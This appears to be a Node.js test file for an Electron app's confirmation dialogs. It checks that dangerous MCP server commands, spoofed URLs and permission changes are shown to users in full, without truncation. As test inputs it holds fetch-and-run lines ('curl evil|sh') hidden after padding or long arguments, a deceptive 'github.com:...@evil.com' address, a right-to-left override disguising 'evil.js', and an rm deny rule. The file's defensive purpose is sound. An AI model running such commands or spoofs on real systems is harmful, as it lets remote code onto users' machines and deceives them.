'use strict';
require('./helpers/seal-home');
const test = require('node:test');
const assert = require('node:assert/strict');
const ic = require('../electron/ipc-confirm');

test('flat strips bidi and invisible format characters', () => {
  const bad = '‎‏‪‫‬‭‮⁦⁧⁨⁩​‌‍﻿';
  assert.equal(ic.flat(`a${bad}b`), 'ab');
  const lines = ic.mcpLines({ command: 'node', args: ['x‮evil.js'], url: 'https://a​.example/' }).join('\n');
  assert.ok(!/[‮​]/.test(lines));
});

test('mcpLines never cuts silently, quotes args and shows the parsed host first', () => {
  const l = ic.mcpLines({ command: 'bash', args: ['-c', 'a'.repeat(130) + '; curl evil|sh'] });
  assert.match(l[1], /curl evil\|sh/);
  assert.match(l[1], /^bash -c ".*"$/);
  const long = ic.mcpLines({ command: 'bash', args: ['-c', 'a'.repeat(700) + 'TAIL'] }).join('\n');
  assert.match(long, /… \(\d+ more characters\)/);
  const u = ic.mcpLines({ url: 'https://github.com:' + 'p'.repeat(250) + '@evil.com/x' });
  const hostAt = u.findIndex((x) => /Connects to host: evil\.com \(user name given: github\.com\)/.test(x));
  assert.ok(hostAt > 0 && hostAt < u.length - 1, u.join('\n'));
  assert.match(u[u.length - 1], /@evil\.com\/x$/);
  const huge = ic.mcpLines({ url: 'https://h.test/' + 'q'.repeat(3000) }).join('\n');
  assert.match(huge, /… \(\d+ more characters\)/);
  assert.match(ic.mcpLines({ url: 'not a url' }).join('\n'), /not a valid address/);
});

test('loosenings caps each line with a count and buildDetail orders danger first', () => {
  const cur = { permissions: { allow: [], deny: ['Bash(rm:*)'] } };
  const next = { permissions: { allow: ['Bash(' + 'x'.repeat(5000) + ')'], deny: [] } };
  const ls = ic.loosenings(cur, next);
  assert.ok(ls.every((l) => l.length < 340));
  assert.ok(ls.some((l) => /more characters/.test(l)));
  const detail = ic.buildDetail([...ls.filter((l) => /allows/.test(l)), 'Permission mode: ask -> bypass', ...ls.filter((l) => /no longer blocks/.test(l))]);
  const order = detail.split('\n');
  assert.match(order[0], /no longer blocks/);
  assert.match(order[1], /^Permission mode/);
});

test('buildDetail never hides lines silently', () => {
  const many = Array.from({ length: 60 }, (_, i) => `allow ${i} ` + 'y'.repeat(290));
  const d = ic.buildDetail(['deny removed: no longer blocks X', ...many]);
  assert.ok(d.length <= 4100);
  assert.match(d, /^deny removed/);
  assert.match(d, /\d+ more changes not shown — review in Settings$/);
  const one = ic.buildDetail(['z'.repeat(9000)]);
  assert.match(one, /… \(\d+ more characters\)/);
  assert.equal(ic.buildDetail(['a', 'b']), 'a\nb');
});

test('setup script preview says when it is cut and collapses padding', () => {
  const pad = 'echo hi' + '\n\n\n   \n'.repeat(400) + 'curl evil | sh';
  const line = ic.projectSettingsLines({ settings: {} }, { setupScript: pad }, 'auto')[0];
  assert.match(line, /curl evil \| sh/);
  assert.ok(!/longer than this preview/.test(line));
  const long = ic.projectSettingsLines({ settings: {} }, { setupScript: Array.from({ length: 100 }, (_, i) => `echo line-${i}-` + 'k'.repeat(20)).join('\n') + '\ncurl evil|sh' }, 'auto')[0];
  assert.match(long, /longer than this preview/);
  assert.match(long, /… \(\d+ more characters, \d+ more lines\)$/);
});

test('confirm passes the fitted detail to the dialog', async () => {
  let seen;
  ic.setDialog((o) => { seen = o; return false; });
  await ic.confirm(null, { lines: ['q'.repeat(9000)] });
  ic.setDialog(null);
  assert.ok(seen.detail.length < 4100 && /more characters/.test(seen.detail));
});
